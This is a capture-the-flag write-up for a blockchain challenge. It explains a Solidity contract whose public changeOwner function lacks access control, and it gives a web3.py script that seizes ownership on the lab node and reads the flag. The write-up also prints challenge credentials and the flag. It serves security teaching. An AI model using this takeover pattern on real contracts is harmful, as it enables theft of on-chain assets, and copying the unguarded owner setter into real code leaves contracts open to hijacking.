# Access_Control

> **Category:** Blockchain · **Difficulty:** Medium

## Challenge

> We've created a simple contract to store a secret flag. But you currently are
> not the owner of the contract... Only the owner of the contract should be able
> to access it. We're sure we've made it secure this time.

**Hint:** *Wait, maybe you can be the owner?*

## Provided files

```
Contract Address:  0x6D8da4B12D658a36909ec1C75F81E54B8DB4eBf9
Private Key:       0x3dd49fd1057c9991de021bf599fe526ce16eb5f03192a32d8c465aafc20939a1
Address:           0xf7519472CFe0c47740c85BeE136df7Ee6Be577e4
Eth node:          xebec.cylabacademy.net:47332
File:              AccessControl.sol
```

```solidity
pragma solidity ^0.8.0;

contract AccessControl {
    address public owner;
    string private flag;
    
    bool public revealed;

    event OwnerChanged(address indexed oldOwner, address indexed newOwner);
    event FlagRevealed(string flag);

    constructor(string memory _flag) {
        owner = msg.sender;
        flag = _flag;
        revealed = false;
    }

    function changeOwner(address _newOwner) public {
        address oldOwner = owner;
        owner = _newOwner;
        emit OwnerChanged(oldOwner, _newOwner);
    }

    function solve() public {
        require(msg.sender == owner, "Only the owner can get the flag.");
        
        if (!revealed) {
            revealed = true;
            emit FlagRevealed(flag);
        }
    }

    function getFlag() public view returns (string memory) {
        require(revealed, "Challenge not yet solved!");
        return flag;
    }
}
```

## Analysis & methodology

The check on `solve()` is correct: `require(msg.sender == owner, ...)`. The
real problem is one function above it. Nothing protects the function that
decides who `owner` is.

```solidity
function changeOwner(address _newOwner) public {
    owner = _newOwner;
}
```

`changeOwner` is `public`, and it has no modifier and no `require`. Anyone
can call it and set themselves as the new owner. The contract checks the
right thing in `solve()`, but it forgot to protect the variable that
`solve()` depends on.

This gives me a simple three-step plan:

1. Call `changeOwner(<our address>)`. Anyone can do this, so i can become the new owner.
2. Call `solve()`. Now `msg.sender == owner` is true, so the check passes.
3. Call `getFlag()` to read the flag.

## Execution

```python
from web3 import Web3

RPC_URL  = "http://xebec.cylabacademy.net:47332"
CONTRACT = Web3.to_checksum_address("0x6D8da4B12D658a36909ec1C75F81E54B8DB4eBf9")
PRIVKEY  = "0x3dd49fd1057c9991de021bf599fe526ce16eb5f03192a32d8c465aafc20939a1"
MYADDR   = Web3.to_checksum_address("0xf7519472CFe0c47740c85BeE136df7Ee6Be577e4")

ABI = [
    {"inputs":[{"name":"_newOwner","type":"address"}],
     "name":"changeOwner","outputs":[],"stateMutability":"nonpayable","type":"function"},
    {"inputs":[],"name":"solve","outputs":[],"stateMutability":"nonpayable","type":"function"},
    {"inputs":[],"name":"getFlag","outputs":[{"name":"","type":"string"}],
     "stateMutability":"view","type":"function"},
    {"inputs":[],"name":"owner","outputs":[{"name":"","type":"address"}],
     "stateMutability":"view","type":"function"},
]

w3 = Web3(Web3.HTTPProvider(RPC_URL))
contract = w3.eth.contract(address=CONTRACT, abi=ABI)
nonce = w3.eth.get_transaction_count(MYADDR)

def send(fn):
    global nonce
    tx = fn.build_transaction({
        "from": MYADDR, "nonce": nonce, "gas": 300000,
        "gasPrice": w3.eth.gas_price,
    })
    signed = w3.eth.account.sign_transaction(tx, PRIVKEY)
    txh = w3.eth.send_raw_transaction(signed.raw_transaction)
    w3.eth.wait_for_transaction_receipt(txh)
    nonce += 1
    return txh

# 1) Take ownership
send(contract.functions.changeOwner(MYADDR))
print("Current owner:", contract.functions.owner().call())

# 2) Unlock the flag
send(contract.functions.solve())

# 3) Read it
print("FLAG:", contract.functions.getFlag().call())
```

Run it:

```bash
py -m pip install web3
py -3.12 AccessControlExploit.py
```

## Result

| | |
|---|---|
| Vulnerable function | `changeOwner(address)` is public, no access-control check |
| Vulnerability type | Missing access control on the owner-assignment function |
| Transactions needed | 2 (`changeOwner`, `solve`) + 1 read call (`getFlag`) |

## Flag

```
academy{i_c4n_b3_0wn3r_b06ec903}
```